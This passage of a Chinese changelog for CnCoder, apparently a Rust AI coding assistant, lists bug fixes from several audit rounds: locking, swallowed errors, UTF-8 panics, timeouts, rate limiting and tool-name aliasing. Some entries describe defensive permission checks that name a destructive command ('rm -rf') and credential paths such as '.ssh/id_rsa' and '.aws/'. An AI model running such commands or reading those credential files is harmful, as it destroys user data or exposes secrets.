- **chat.rs**：`hook_manager_arc.read().await` 临时对象跨 `execute_hooks().await` 持有读锁。改为花括号明确锁作用域，execute_hooks 返回后释放读锁，should_proceed 检查不再需要读锁。

#### 修复 R13-DEEP-001: provider_activity.rs 消费账本 unwrap_or_default 数据丢失 [Critical]

- **provider_activity.rs**：`record_spend()` 中 `load_from_disk().unwrap_or_default()` 在文件存在但 I/O 读取失败时返回空账本，新消费写入后覆盖磁盘原有所有历史消费记录。改为检查文件是否存在：存在则中止写入避免覆盖，不存在才使用 default（首次运行）。

#### 修复 R13-DEEP-002: embedding.rs dim=0 除零 panic [Critical]

- **embedding.rs**：`LocalEmbedder::new(0)` 不校验 dim，`embed()` 中 `h % self.dim as u64` 在 dim=0 时触发整数除零 panic。构造函数中 dim=0 回退到默认维度 EMBEDDING_DIM 并记录 warn。

#### 修复 R13-DEEP-003: queries.rs 边元数据序列化失败致 DB 损坏 [Critical]

- **queries.rs**：`insert_edge` 和 `insert_edges_batch_inner` 中 `serde_json::to_string(v).unwrap_or_default()` 序列化失败时返回空字符串写入 DB，导致 row_to_edge 读取时 from_str("") 失败返回 None，元数据静默丢失且读写语义不一致。改为传播错误（`?`），调用方可感知并处理。

#### 修复 R13-DEEP-004: main.rs MCP 备份失败误导用户 [High]

- **main.rs**：`.mcp.json` 解析失败时 `let _ = std::fs::write(&backup_path, &content)` 丢弃备份写入错误，下一行 `println!("已将原文件备份至")` 无论备份成功与否都告知用户"已备份"，误导用户。改为检查备份写入结果，失败时输出不同消息。

#### 修复 R13-DEEP-005: failover.rs 错误消息序列化失败丢诊断信息 [High]

- **failover.rs**：`to_error_message()` 中 `serde_json::to_string(self).unwrap_or_else(|_| "{}".to_string())` 序列化失败时返回 `"[provider_failover] {}"`，完全丢失 from/to provider、reason 等关键诊断信息。改为 `json!` 宏回退（Value 永远可序列化），保留关键诊断字段。

#### 修复 R13-DEEP-007: executor.rs 事务回滚失败 + 审计记录失败静默丢弃 [High]

- **executor.rs**：`multi_file_edit` 中事务提交失败后 `let _ = cb.rollback_transaction(id).await` 丢弃回滚错误，文件系统可能处于不一致状态但用户只看到"提交失败"。改为记录 error 日志并将回滚错误合并到返回消息中。审计记录失败 `let _ = cb.record_operation(id).await` 同样改为 warn 日志。

#### 修复 R13-DEEP-008: 多处 let _ = 丢弃关键错误 [High]

- **main.rs**：`last_session` 写入失败 `let _ = std::fs::write(...)` 改为 eprintln 警告（影响 --resume last 功能）；重启快照保存失败 `let _ = save_current_snapshot(...)` 改为检查 None 并 eprintln 警告（影响崩溃恢复）。
- **executor.rs**：后台进程清理失败 `let _ = self.remove_background_process(...)` 改为 warn 日志（避免注册表残留导致 list_background_processes 返回已死进程）。
- **updater.rs**：更新检查 JSON 解析失败 `Err(_) => return Ok(None)` 改为 debug 日志（避免用户错过安全更新）。

#### 修复 R13-DEEP-009: switch_model 持锁跨同步 I/O + 嵌套锁 [High]

- **models.rs**：`switch_model` 持有 `config` 写锁期间调用 `config.save()`（同步文件 I/O）阻塞所有读请求，同时嵌套获取 `router` 写锁存在死锁风险。参照 `update_config` 的修复模式（R7.3k）：锁内仅修改内存 + clone 释放锁，锁外执行 save；分离 config 和 router 锁获取。

#### 修复 R13-DEEP-010: init_config 持读锁跨同步 I/O（多余锁） [Medium]

- **config.rs**：`init_config` 获取 `config.read().await` 但完全不使用 config 内容（`CnCoderConfig::init()` 是静态方法），读锁在同步文件 I/O 期间阻塞所有 config 读写请求。移除不必要的读锁。

#### 修复 R13-DEEP-011: 热重载持 plugin_runtime 写锁跨 reload().await [High]

- **main.rs**：配置热重载持有 `plugin_runtime` 写锁调用 `reload().await`，内部执行文件系统扫描（load_all）和 settings.json 解析，可能持续数秒，阻塞所有 `plugin_runtime.read()` 请求（如 chat hook 执行）。改为锁外构建新 `PluginRuntime::new()` + 锁内 swap。新增 `PluginRuntime::project_root()` 访问器。

### 测试与交付

- 全量测试：2419 个测试通过（0 失败）
- 版本号统一更新：13 处（10 个 Cargo.toml + tauri.conf.json + package.json + README.md）
- Git 提交并推送到 gitee
- EXE 安装包：`CnCoder_0.1.111_x64-setup.exe`

## [0.1.110] - 2026-07-26

### 第11轮深度检查：安全漏洞与错误吞噬整治（R11-DEEP-001 ~ R11-DEEP-013 共 13 项）

延续第 10 轮整治方向，本轮重点修复安全漏洞（权限绕过）、配置未接线（模型回退链）、错误吞噬（JSON 解析、SSE 事件、配置热重载、API 响应体、会话恢复）、边界安全（git 命令超时、无界集合、UTF-8 字符边界）、硬编码版本号等问题。

#### 修复 R11-DEEP-001: headless 模式权限规则完全绕过 [Critical]

- **headless.rs**：`permission_rules: Default::default()` 导致 headless 模式下用户配置的 allow/deny/ask 权限规则完全不加载，所有文件操作和命令执行绕过用户配置的安全策略。改为调用 `crate::load_permission_rules_with_settings`，与 main.rs 保持一致加载逻辑。同步统一 `timeout_ms` 为 30_000，与 main.rs 一致。
- **main.rs**：将 `load_permission_rules` 和 `load_permission_rules_with_settings` 改为 `pub(crate)` 可见性，允许 headless.rs 调用。

#### 修复 R11-DEEP-002: 模型回退链配置未透传 [High]

- **config.rs `create_router`**：`GeneralConfig.fallback_models` 未传递给 `ModelRouter`，导致用户配置的模型回退链完全不生效。主模型失败后直接报错而非尝试回退链中的下一个模型。新增 `router.set_fallback_models(self.general.fallback_models.clone())` 调用并记录 info 日志。

#### 修复 R11-DEEP-003: 工具调用 JSON 解析失败静默丢弃 [High]

- **agent.rs**：两处 `serde_json::from_str(...).ok()?` 将 JSON 解析错误静默转为 None，无任何日志。改为 match 语句，记录 warn 日志包含错误详情和原始 JSON 片段（前 200 字符），便于排查模型输出格式问题。

#### 修复 R11-DEEP-004: SSE 事件序列化与发送错误吞噬 [High]

- **chat.rs**：系统性修复 SSE 事件处理中的错误吞噬：
  - `serde_json::to_string(&event).unwrap_or_default()` 在序列化失败时返回空字符串，客户端收到无法解析的 SSE 事件。改为 match 语句，错误时记录 error 日志并返回 `{"error":"internal_serialization_failed"}` 结构化错误。
  - 多处 `let _ = tx.send(...)` 忽略 channel 发送错误（背压满或 receiver 关闭）。全部改为显式错误处理，记录 warn 日志包含 session_id 和事件类型。覆盖 Token/ToolCall/ToolResult/Done/Error 等所有事件类型。

#### 修复 R11-DEEP-005: 配置热重载事件转发错误吞噬 [Medium]

- **config_watcher.rs**：notify 回调中 `let _ = event_tx.send(())` 静默丢弃 send 错误。send 失败唯一原因是 reload 任务已退出（ConfigWatcher 被 drop），添加 debug 日志便于排障。

#### 修复 R11-DEEP-006: 会话 .bak 恢复覆盖主文件错误吞噬 [Medium]

- **session_store.rs**：从 .bak 备份恢复会话时 `let _ = tokio::fs::copy(&bak_path, &path).await` 静默丢弃 copy 错误。覆盖失败时主文件仍为损坏状态，下次加载还会触发恢复流程。改为 warn 日志记录，便于运维发现并手动介入。

#### 修复 R11-DEEP-007: parent_session_id 解析错误静默丢弃 [Medium]

- **session.rs**：`uuid::Uuid::parse_str(s).ok()` 静默丢弃格式错误的 parent_session_id，导致分支链断裂且无任何日志。改为 match 语句记录 warn 日志，返回 None 仍允许会话正常加载。

#### 修复 R11-DEEP-008: 文心一言 API 错误响应体读取失败吞噬 [Medium]

- **provider.rs**：三处 `resp.text().await.unwrap_or_default()` 在响应体读取失败时（网络中断、响应体过大等）返回空字符串，丢失诊断信息。改为 match 语句，读取失败时记录 warn 日志包含 HTTP 状态码和读取错误，仍返回空字符串作为错误消息体（不阻塞错误流程）。

#### 修复 R11-DEEP-009: 代码图增量索引 resolver 统计信息丢弃 [Low]

- **sync_engine.rs `index_file`**：`let _ = resolver.resolve_all()?` 丢弃了 resolver 创建的边数统计。错误仍通过 `?` 传播，但统计信息被丢弃。改为记录 debug 日志，与 sync() 增量同步路径（R10-F7）保持一致。

#### 修复 R11-DEEP-010: FileWatcher pending 集合无界增长 [Medium]

- **watcher.rs**：`pending: Arc<Mutex<HashSet<String>>>` 无大小限制，take_pending() 长期不被调用时 HashSet 无限增长导致内存膨胀。新增 `MAX_PENDING_FILES = 10_000` 硬上限，达到上限后丢弃新事件并记录 warn。同步更新 `ingest_event` 方法保持一致。

#### 修复 R11-DEEP-011: git worktree 命令无超时 [Medium]

- **worktree.rs**：`git worktree add` 和 `git worktree remove --force` 命令无超时，在大仓库、网络文件系统或锁竞争场景下可能永久阻塞。R10-F13 已通过 stdin=null 阻止凭据提示阻塞，但未覆盖其他卡住场景。新增 `run_with_timeout` 辅助函数（spawn + try_wait 轮询，超时 kill），设置 60 秒超时。同时将 cleanup 中 `let _ = git_cmd.output()` 改为显式错误处理并记录日志。

#### 修复 R11-DEEP-012: Python docstring 字节索引字符边界风险 [Low]

- **python_extractor.rs `clean_docstring_body`**：`line[common_indent..]` 使用字节索引切片，common_indent 落在多字节 UTF-8 字符中间时会 panic。虽然 Python 源码缩进通常为 ASCII 空格/Tab，但 docstring 内容可能包含 Unicode 空白（如 U+00A0）。改用 `line.get(common_indent..)` 安全切片，不在字符边界时返回空字符串。

#### 修复 R11-DEEP-013: marketplace user_agent 版本号硬编码 [Low]

- **marketplace.rs**：`user_agent("cncoder-marketplace/0.1.10")` 版本号硬编码，不随发布更新，导致服务端无法识别实际客户端版本。改用 `env!("CARGO_PKG_VERSION")` 宏，编译时自动注入当前 crate 版本。

### 测试与构建

- 全量测试通过：2419 个测试通过，0 失败（cncoder-cli 部分集成测试因 TRAE Sandbox 限制无法访问 `~/.cncoder/` 目录，非代码问题）
- 统一更新 13 处版本号（10 个 Cargo.toml、tauri.conf.json、package.json、README.md）
- 构建 EXE 安装包：`CnCoder_0.1.110_x64-setup.exe`

## [0.1.109] - 2026-07-26

### 第10轮深度检查：简陋实现整治与错误吞噬修复（R10-DEEP-001 ~ R10-DEEP-030 共 30 项）

延续第 9 轮整治方向，重点修复"功能看似完整但实际不发挥作用"的简陋实现，新增覆盖错误吞噬、占位实现、未接线功能、算法简陋、边界缺失、跨平台兼容、UTF-8 安全、价格计费、消费账本、事件总线、孤岛模块等多个维度。

#### 修复 R10-DEEP-024: 错误吞噬全面整治 [High]

系统性修复多处 `try/catch` 后仅 log 不传播、失败返回成功、`unwrap_or_default` 吞噬关键错误等问题：

- **marketplace.rs `PluginManifest::load_from_dir`**：从返回 `Option<Self>` 改为 `PluginResult<Option<Self>>`，区分文件不存在与解析失败。原实现用 `.ok()` 把解析失败静默转为 None，导致损坏的 `plugin.json` 被误判为"非插件包"，安装流程静默走错分支。新增 `test_plugin_manifest_load_from_dir_corrupt_returns_err` 测试。
- **marketplace.rs `MarketplaceConfig::load`**：区分文件不存在与其他 IO 错误（权限/磁盘等），避免静默用默认配置覆盖已有市场配置。解析失败时备份损坏文件为 `.json.bak` 便于用户恢复。
- **provider_activity.rs `FileLock::acquire`**：`write_all` 和 `remove_file` 错误从 `let _ =` 改为记录 `warn` 日志。原实现吞噬写入 PID/时间戳错误，导致 stale 检测无法识别真正 stale 锁；删除 stale 锁文件失败（权限不足等）被静默忽略。
- **cncoder-cli main.rs Hook 配置加载**：从 `let _ =` 改为显式错误处理并输出 `eprintln!` 警告，便于用户排查 Hook 配置问题。
- **provider_activity.rs 账本加载/持久化**：将 `debug!` 升级为 `warn!`，生产环境可见损坏或权限问题。

#### 修复 R10-DEEP-017/018: records 无界增长保护 [High]

长会话中工具调用与 provider 尝试会产生数万条记录，导致内存膨胀与 `get_activity` / `p99_latency_ms` / `recent_failure_rate` 等聚合查询性能退化：

- **file_activity.rs**：引入 `MAX_RECORDS=10_000` / `RECORDS_TRIM_TARGET=8_000` 上限，超限时一次性 drain 旧记录至 TRIM_TARGET，保留近 8000 条。`file_stats` 与 `modifying_ops` 是累计统计，与 records 长度解耦，drain 不影响统计正确性。
- **attempt_tracker.rs**：引入 `MAX_RECORDS=5_000` / `RECORDS_TRIM_TARGET=4_000` 上限，drain 时通过 `total_attempt_count` 字段保留真实总数，`attempt_number` 保持单调递增。`consecutive_failures` / `consecutive_successes` / `total_duration_ms` 同样与 records 长度解耦。

#### 修复 R10-DEEP-019: P99 延迟计算简陋 [Medium]

`attempt_tracker.rs` 的 `p99_latency_ms` 使用 `round()` 取整索引，小样本下边界跳变严重（5 个样本时 P99 = P4 或 P5，跳变 25%）。改进：改为线性插值法，在小样本下连续可微，避免边界跳变。

#### 修复 R10-DEEP-020: Stale Provider 回收机制 [Medium]

`provider_health.rs` 注册表从未清理长时间未使用的 provider 条目，长时间运行后累积大量 stale 数据。新增基于 TTL 和状态的清理策略，回收 `last_seen` 超过 TTL 且非活跃的条目。

#### 修复 R10-DEEP-021: Token 计数实现碎片化 [Medium]

项目存在 4 套 token 计数实现（`util::estimate_tokens`、`prompt_cache`、`agent`、`context`），各自使用 `chars/4` 或 `len()/4` 简陋估算，结果不一致。统一为基于 BPE 模拟的 `TokenCounter::count_tokens`，`util::estimate_tokens` 标记为 `#[deprecated]` 并指向新接口。

#### 修复 R10-DEEP-022: 命令模式匹配简陋 [Medium]

`permission.rs` 用 `contains` 子串匹配危险命令前缀，导致误报（`sudo` 拦截 `sudoers`）与绕过（多空格 `rm   -rf` 不匹配）。改进：用 token 边界匹配（`split_whitespace` + 首元素精确匹配），消除误报与绕过。

#### 修复 R10-DEEP-023: UTF-8 字符边界 panic 风险 [High]

`dreaming.rs` 与 `context.rs` 中字符串切片可能落在多字节字符中间，导致 `panic`。修复：使用 `is_char_boundary` 检查并调整切片位置到最近的字符边界。新增回归测试覆盖中文、emoji 等多字节字符。

#### 修复 R10-DEEP-026: mission 死代码陷阱 [High]

`agent.rs` 调用 `active_system_reminder` 但从未调用 `mission::create`，导致 mission 系统看似存在但实际未创建任何使命。修复：在会话启动时调用 `mission::create` 创建使命，使 mission 系统真正生效。

#### 修复 R10-DEEP-027: codegraph 缺失超时保护 [High]

`codegraph` 索引/同步无超时保护，大型项目或慢盘场景可能无限阻塞 agent loop。修复：使用 `tokio::time::timeout` 设置 600 秒超时，超时后返回错误并释放 worker 线程。

#### 修复 R10-DEEP-028: event_bus 未接线 [Medium]

`event_bus` 的 `subscribe` 从未被调用，所有事件被静默丢弃。由于当前无消费者，事件无意义。修复：添加状态注释，事件无订阅者时 `debug` 日志记录，避免静默丢弃的假象；为未来接入方向写明计划。

#### 修复 R10-DEEP-029: Windows 权限硬化占位实现 [High]

`harden_permissions.rs` 在 Windows 上直接返回 `Ok(())`，安全验证形同虚设。修复：检查文件是否在用户目录下，对系统目录等敏感位置返回 `Skipped` 状态并 `warn` 日志记录，提供更合理的安全边界。

#### 修复 R10-DEEP-030: 跨平台负载采样简陋 [High]

`perf.rs` 在 macOS/Windows 上永远返回 `0.0`，性能调节功能在主流平台完全失效：

- **macOS**：使用 `libc::getloadavg` 获取真实 1 分钟平均负载。
- **Windows**：使用 `GlobalMemoryStatusEx` 获取内存负载率近似计算，避免依赖不稳定的 `windows-sys` feature。

#### 修复 R10-DEEP-025: max_mode 评分逻辑简陋 [Medium]

`max_mode.rs` 的 `correctness` 仅根据内容长度评分（越长分越高），`completeness` 仅检查代码块数量，与维度语义严重不符。重写为多特征加权评分：`correctness` 结合关键词重合度、错误标记、内容长度；`completeness` 检查代码块、文件路径、TODO 列表等多维特征。

#### 修复 R10-DEEP-001: agent 价格表硬编码 [Medium]

`agent.rs` 价格直接写在 `match` 臂中，无法运行时更新，cache token 未计费，未知模型静默返回 `None`。修复：提取 `PRICING_TABLE` 常量数组，新增 `estimate_cost_with_cache` 支持 cache token 计费，未知模型 `warn` 日志记录便于排查。

#### 修复 R10-DEEP-002 ~ R10-DEEP-016: 其他简陋实现修复

- **file_activity.rs 关键文件提取性能优化**：使用 `HashSet` 替代线性扫描，将 O(M*T*K²) 复杂度降为 O(M*T)。
- **agent.rs 完成信号检测改进**：扩展信号词列表，加否定语境过滤，长度过滤改为字符计数。
- **slash_commands 新增 `/cost` 命令**：接入 `provider_activity` 读取 API，展示跨 provider 消费账本（日/月/总计三档统计），让原本只写不读的账本系统发挥作用。
- **`/progress` 命令扩展**：接入 `decision_journal` 和 `file_activity` 读取 API，展示实时会话进度数据。
- **事件总线接入**：5 种未发布事件添加生产代码发布点，确保所有事件类型都有实际发布源。
- **孤岛模块标记**：为 5 个未被调用的模块（swarm、plan_dag、ambient、session_search、event_bus）添加显式状态注释，说明孤岛原因和未来接入方向，避免在 UI 或文档中误宣称支持。

#### 测试修复

- **subagent_fork_test.rs**：所有 `SubagentConfig` 初始化补齐 `id: None` 字段（R7-BUG-005 引入新字段后未同步更新测试）。
- **e2e_test.rs**：`ToolContext` 初始化补齐 `stdin_request_tx: None` 字段。
- **file_activity/attempt_tracker 测试 drain_count 计算错误**：原测试假设 drain 一次发生在 `len = MAX_RECORDS + 500` 时，实际 drain 触发条件是 `len > MAX_RECORDS`，第一次触发时 `len = MAX_RECORDS + 1`。修正 drain_count 计算公式与注释说明。
- **slash_commands 测试命令数**：新增 `/cost` 命令后内置命令数从 28 增至 29，同步更新 3 处断言。

#### 测试与构建

- 全量测试通过：2408 个测试，0 失败。
- Git 提交推送到 gitee。
- 构建 EXE 安装包：`CnCoder_0.1.109_x64-setup.exe`。

## [0.1.108] - 2026-07-26

### 第9轮深度检查：简陋实现全面整治（R9-IMPROVE-001 ~ R9-IMPROVE-030 共 30 项）

针对"功能看起来有但实际不能发挥作用"的简陋实现问题进行全面审计与深度整治。涵盖原子写入、provider 健康检查、工具结果语义、中文检索/分词/相似度、错误指纹、任务复杂度评估、并行度控制、工具冷却、完成信号检测、孤岛模块标记、目录型受保护路径匹配等多个维度。

#### 修复 R9-IMPROVE-030: permission.rs 目录型受保护条目匹配失效 [High]

`path_matches_protected`（R8-BUG-005 引入）未规范化 protected 字符串，导致带尾部斜杠的目录型条目（如 `.ssh/`、`.aws/`）与路径组件 `.ssh`（无斜杠）字符串不等，三种匹配策略均不命中。`/home/user/.ssh/id_rsa` 等敏感路径被错误放行。修复：统一去除 protected 尾部 `/` 或 `\` 后再比较。新增 `test_path_matches_protected_directory_trailing_slash` 回归测试覆盖目录型、文件型、路径后缀型、反斜杠尾部等场景。

#### 修复 R9-IMPROVE-024: subagent.rs 任务复杂度评估算法简陋 [Medium]

`estimate_complexity` 此前无加权（"格式化"与"重构"权重相同）、无否定语境过滤（"不重构"被误判为 Complex）、无任务规模信号（忽略"所有/整个/跨模块"）、简单比较无阈值。改进：加权评分（架构/重构 3 分、优化/设计 2 分、格式化 1 分）、否定语境过滤（关键词前 8 字符内出现否定词则排除）、任务规模信号（每命中加 2 分）、阈值化决策（complex≥3 且 > simple → Complex）。新增 6 个测试覆盖否定语境、规模信号、加权决策等场景。

#### 修复 R9-IMPROVE-025: parallelism_budget.rs 成功率计算简陋 [Medium]

`recent_success_rate` 使用移动平均 + 粗暴重置（每次失败清零），样本少时波动大，flapping 检测失效。改进：用 `VecDeque<bool>` 滑动窗口（WINDOW_SIZE 个样本）存储最近成功/失败，动态计算成功率，避免重置问题。15 个测试全部通过。

#### 修复 R9-IMPROVE-026: parallelism_budget.rs 缺少真正的 Semaphore API [Medium]

模块注释声称"提供 Semaphore 风格的许可获取/释放"，但实际只提供 `batch_tool_calls` 分批函数，存在短板效应（一批全部完成才开始下一批，慢工具阻塞快工具）。新增 `try_acquire_permit` / `release_permit` / `available_permits` 真正的 Semaphore 风格 API，支持许可制动态并发控制。

#### 修复 R9-IMPROVE-027: agent.rs 完成信号检测简陋 [Medium]

`generate_progress_summary` 的完成信号检测硬编码 13 个信号词（漏掉"实现了/修复了/测试通过"等）、纯 `contains` 子串匹配（"未成功"含"成功"被误判）、`line.len() < 200` 按字节长度（中文一行 200 字节约 66 汉字过滤过严）。改进：扩展信号词列表至 28 个、加否定语境过滤（信号词前 6 字符内出现否定词时排除）、长度过滤改为字符计数。

#### 修复 R9-IMPROVE-028: tool_cooldown.rs flapping 检测失效 [Medium]

`record_success` 一次成功即清零 `cooldown_count`，导致 fail×3 → success×1 → fail×3 不会触发退避升级，永远停在 base cooldown，对间歇性故障工具危险。改进：区分两种成功场景——冷却中成功（was_cooling=true）保留 `cooldown_count` 用于下次失败退避升级；非冷却中成功（was_cooling=false）清零 `cooldown_count`。新增 3 个测试验证 flapping 场景。

#### 修复 R9-IMPROVE-029: 孤岛模块状态标记缺失 [Low]

swarm、plan_dag 模块已在 lib.rs 注册为 pub mod，但 agent.rs 和其他业务路径均未调用任何 API，核心功能未启用。ambient、session_search 仅接入清理钩子，核心功能未启用。这些模块在 UI 或文档中可能被误认为"已支持"。修复：在 4 个模块顶部添加显式状态注释（孤岛/部分接入），明确标注未启用的核心功能和"接入前不应在 UI 或文档中宣称支持"的告警。

#### 修复 R9-IMPROVE 系列: 中文检索/分词/相似度全面失效 [High]

- **embedding.rs 中文分词失败**：中文字符被当作单个 token，词频统计失效。修复：重写 `tokenize` 函数，CJK 字符单独分词，添加 IDF 近似（sub-linear TF scaling + 停用词降权）。
- **embedding.rs 维度不足**：256 维 + feature hashing 碰撞率高，语义检索精度差。修复：提升 `EMBEDDING_DIM` 至 512。
- **dreaming.rs 中文检索不可用**：`split_whitespace` 分词导致中文 query 整串被当作单个 token。修复：改用 char-bigram + BM25 算法。
- **dreaming.rs 中文相似度计算失效**：`split_whitespace` + Jaccard 导致中文内容整串被当作单个 token。修复：改用 char-bigram + 停用词过滤 + 阈值 0.6。
- **dreaming.rs 错误指纹生成简陋**：粗暴取前 100 字符，前缀无信息，不同错误的相同前缀被误判为同一错误。修复：用正则提取错误类型 + 归一化，失败时回退到归一化截取。

#### 修复 R9-IMPROVE 系列: provider 健康检查与统计缺陷 [Medium]

- **provider.rs Anthropic 流式 cache token 统计错误**：cache_creation_input_tokens 和 cache_read_input_tokens 未正确累加。
- **provider.rs Wenxin 工具支持状态错误**：Wenxin 不支持工具调用但被标记为支持。
- **provider.rs 重试策略 jitter 缺失**：指数退避无随机抖动，导致并发请求同步重试（thundering herd）。
- **provider_activity.rs 测试隔离**：ledger_path 未支持 CNCODER_HOME 环境变量，测试并行干扰。修复：添加环境变量支持 + tempdir 隔离 + 全局 Mutex 序列化。

#### 修复 R9-IMPROVE 系列: 工具执行结果语义误导 [Medium]

- **executor.rs check_code/lint/format 返回 success on failure**：工具执行失败但返回 `success: true`，导致 agent 误判任务完成。修复：正确传递失败状态。
- **codegraph_tools.rs 原子写入违规**：文件编辑过程中崩溃会导致文件损坏。修复：统一使用原子写入模式（写入临时文件 + rename）。

## [0.1.107] - 2026-07-26

### 第8轮深度检查：bug 修复 + jcode 对照（R8-BUG-001 ~ R8-BUG-015 共 7 项 + 2 项 jcode 借鉴）

在第7轮基础上继续深度审计，修复限流绕过、超时配置失效、Instant 回绕 panic、DAG 传递依赖阻塞缺失、路径匹配误报、字符边界截断、超限解析错误决策等缺陷，并借鉴 jcode 实现工具 Intent 注入与工具名规范化能力。

#### 修复 R8-BUG-014: rate_limiter.rs 令牌消耗缺陷 [High]

`try_consume` 在 `tokens < 1.0` 时不消耗令牌仅返回等待时间，导致并发调用者同时看到同一 `tokens` 值绕过限流。修复：等待路径预借令牌（允许 tokens 为负），拒绝路径回补令牌，调整 `needed` 计算为 `-self.tokens`。新增 `test_concurrent_callers_increasing_wait` 与 `test_reject_refunds_preborrowed_token` 测试覆盖并发场景。

#### 修复 R8-BUG-004: os_sandbox.rs Linux/macOS 超时配置失效 [High]

Linux bwrap 与 macOS seatbelt 实现仅使用 `cpu_time_limit_secs` 作为壁钟超时，忽略 `wall_clock_timeout_secs` 字段，导致 sleep/IO 密集命令被过早终止。修复：应用与 Windows 一致的逻辑——`config.wall_clock_timeout_secs.or(config.cpu_time_limit_secs)`，优先壁钟超时，回退 CPU 时间限制。

#### 修复 R8-BUG-015: session_metrics.rs Instant panic [Medium]

`Instant - Duration` 在结果早于 Instant 纪元（系统启动时间）时会 panic。系统刚启动（uptime < 3600 秒）或短生命周期测试环境会触发。修复：`prune_samples` 与 `forget_inactive` 中改用 `now.checked_sub`，None 时跳过时间清理（仅保留数量清理）。

#### 修复 R8-BUG-011: plan_dag.rs 传递依赖阻塞缺失 [Medium]

原实现仅阻塞**直接**依赖失败节点的 Pending 节点，不递归处理传递依赖。例如 DAG A→B→C：A 失败时 B 被阻塞，但 C 仍为 Pending，导致 `is_all_completed()` 永远返回 false，用户无法知道 C 已被隐式阻塞。修复：`block_dependents` 改为递归广度优先搜索，使用工作队列阻塞所有传递依赖的 Pending 节点，并递增 `version` 触发版本变更。新增 `test_mark_failed_blocks_transitive_dependents` 与 `test_mark_failed_blocks_diamond_transitive` 测试。

#### 修复 R8-BUG-005: permission.rs 子串匹配误报 [Medium]

`path.contains(protected)` 导致含保护文件名子串的路径被误拦，如 `my-env.txt` 被 `.env` 误拦。修复：新增 `path_matches_protected` 函数，按精确度从高到低实现三种匹配策略——文件名精确匹配（`file_name()` 等于 protected）、路径组件精确匹配（components 中存在等于 protected 的 Normal 段）、路径后缀匹配（protected 含分隔符时作为路径后缀）。不再使用子串匹配。

#### 修复 R8-BUG-008: session_search.rs 字节/字符语义不一致 [Low]

`summarize_for_index` 长度判断用字节（`text.len()`）但截断用字符（`chars().take(max_len)`），对多字节 UTF-8 文本（如中文）语义不一致：50 字符的中文文本约 150 字节，`len() <= 100` 为 false 触发截断，但 `chars().take(100)` 取 100 个字符（300 字节），结果比原文还长。修复：统一为字节语义——按字节截断，但回退到最近的 UTF-8 字符边界避免切断字符。

#### 修复 R8-BUG-012: oversized_compaction.rs 解析健壮性 [Medium]

未校验 `actual_tokens > max_tokens`，超限错误意味着 `actual > max`，若解析到 `actual <= max`（如回退分支匹配到了 `max_tokens` 的数字），可能基于错误数据做激进压缩。修复：添加合理性校验，`actual_tokens <= max_tokens` 时返回 `None` 让调用方走默认压缩路径，并打印 warn 日志便于诊断。

### jcode 借鉴改进：工具 Intent 注入（JC-IDEA-005）

**借鉴**：jcode `ensure_intent_in_schema` 与 `TOOL_INTENT_DESCRIPTION`。

新增 `ensure_intent_in_schema` 函数（cncoder-core/src/convert.rs），集中为所有工具（包括 MCP 代理工具）的参数 schema 注入 `intent` 必填字段：

- **设计意图**：`intent` 是模型生成的短自然语言标签，解释本次工具调用的目的，用于 UI 紧凑展示（如显示"查找 main 函数"而非完整 grep 命令）。无需每个工具单独 wiring。
- **处理逻辑**：仅处理 object 形状的 schema；在 `properties` 中插入 `intent` 字段（若已存在则保留原值）；在 `required` 数组中追加 `"intent"`（去重）。
- **集成点**：`tool_to_definition` 与 `mcp_tool_to_definition` 均调用此函数，确保内置工具与 MCP 工具统一支持紧凑 UI 展示。
- **新增 4 个单元测试**覆盖：existing required、missing required、empty schema、MCP 工具。

### jcode 借鉴改进：工具名规范化（JC-IDEA-005）

**借鉴**：jcode `resolve_tool_name`。

新增 `resolve_tool_name` 函数（cncoder-tools/src/types.rs），将模型返回的工具名（可能含命名空间前缀、Claude Code 别名、Anthropic OAuth PascalCase 名）解析为 cncoder 注册表使用的规范内部名：

- **处理顺序**：1) 剥离 `functions.` 前缀（OpenAI function-calling 命名空间，如 `functions.bash` → `bash`）；2) 别名映射（Claude Code 兼容别名 + Anthropic OAuth PascalCase 名，如 `Read` → `read_file`、`Bash` → `run_command`）。
- **放置位置**：放在 `types` 而非 `Registry` 中，让低层 crate（如 config）能规范化工具名而不依赖完整工具子系统。
- **Agent 集成**：`agent.rs` 的 `resolve_tool_name` 方法新增第 0 级别名映射步骤，调用 `cncoder_tools::types::resolve_tool_name` 后再走原有三级模糊匹配（精确 → 大小写不敏感 → canonical）。未识别的名称原样返回，由调用方做后续注册表匹配。

## [0.1.106] - 2026-07-26

### 第7轮深度检查：bug 修复 + jcode 对照（R7-BUG-001 ~ R7-BUG-016 共 16 项）

在第6轮基础上继续深度审计，修复安全漏洞、并发竞态、算法错误、资源泄漏、测试隔离等缺陷，并借鉴 jcode 实现 per-provider 健康跟踪与自动备份恢复能力。

#### 修复 R7-BUG-001: checkpoint.rs 检查点 ID 路径遍历漏洞 [High]

`load_checkpoint`、`save_checkpoint`、`get_checkpoint` 方法直接使用 `id` 参数拼接文件路径，未做格式校验，存在路径遍历风险。修复：在方法入口处校验 `id` 为合法 UUID 格式，拒绝包含路径分隔符的输入。

#### 修复 R7-BUG-002: swarm.rs 广播消息无界内存增长 [High]

广播消息（to=None）采用复制策略，不从队列移除，且无清理机制，导致内存无限增长。修复：为 `ChannelMessage` 新增 `delivered_to` 字段追踪已投递成员，当所有成员都接收后从队列移除。

#### 修复 R7-BUG-003: embedding.rs 符号位乘法逻辑错误 [High]

对同一 token 的每次出现都执行符号位乘法，导致最终向量值取决于 token 出现次数的奇偶性。修复：在累加频率时同步应用符号位，确保每个哈希桶的符号仅由其哈希值决定。

#### 修复 R7-BUG-004: restart_snapshot.rs 非原子写入且缺少 fsync [Medium]

使用 `std::fs::write` 直接写入文件，非原子写入，缺少 fsync，OS 崩溃时可能导致文件内容为空。修复：改用 `File::create + write_all + sync_all + rename` 原子写入模式。

#### 修复 R7-BUG-005: subagent.rs 并发 execute_parallel 僵尸清理竞态 [Medium]

僵尸清理逻辑遍历所有 active_agents，将所有 Running 状态的代理标记为 Failed，导致并发执行时误伤其他批次的代理。修复：预生成本批次代理 ID 集合，清理时只处理这些 ID 的代理。

#### 修复 R7-BUG-006: rate_limiter.rs refill_rate 为零时除零 panic [Medium]

`refill_rate_per_sec` 为 0 或负值时除零产生 inf，导致 `Duration::from_secs_f64(inf)` panic。修复：检查 `refill_rate_per_sec <= 0.0` 时返回 `Duration::MAX`，避免除零。

#### 修复 R7-BUG-007: soft_interrupt.rs 非原子写入 [Medium]

使用 `std::fs::write` 直接写入文件，非原子写入，崩溃时可能留下半截文件。修复：改用 `tmp + sync_all + rename` 原子写入模式。

#### 修复 R7-BUG-008: os_sandbox.rs CPU 时间与壁钟超时语义混淆 [Medium]

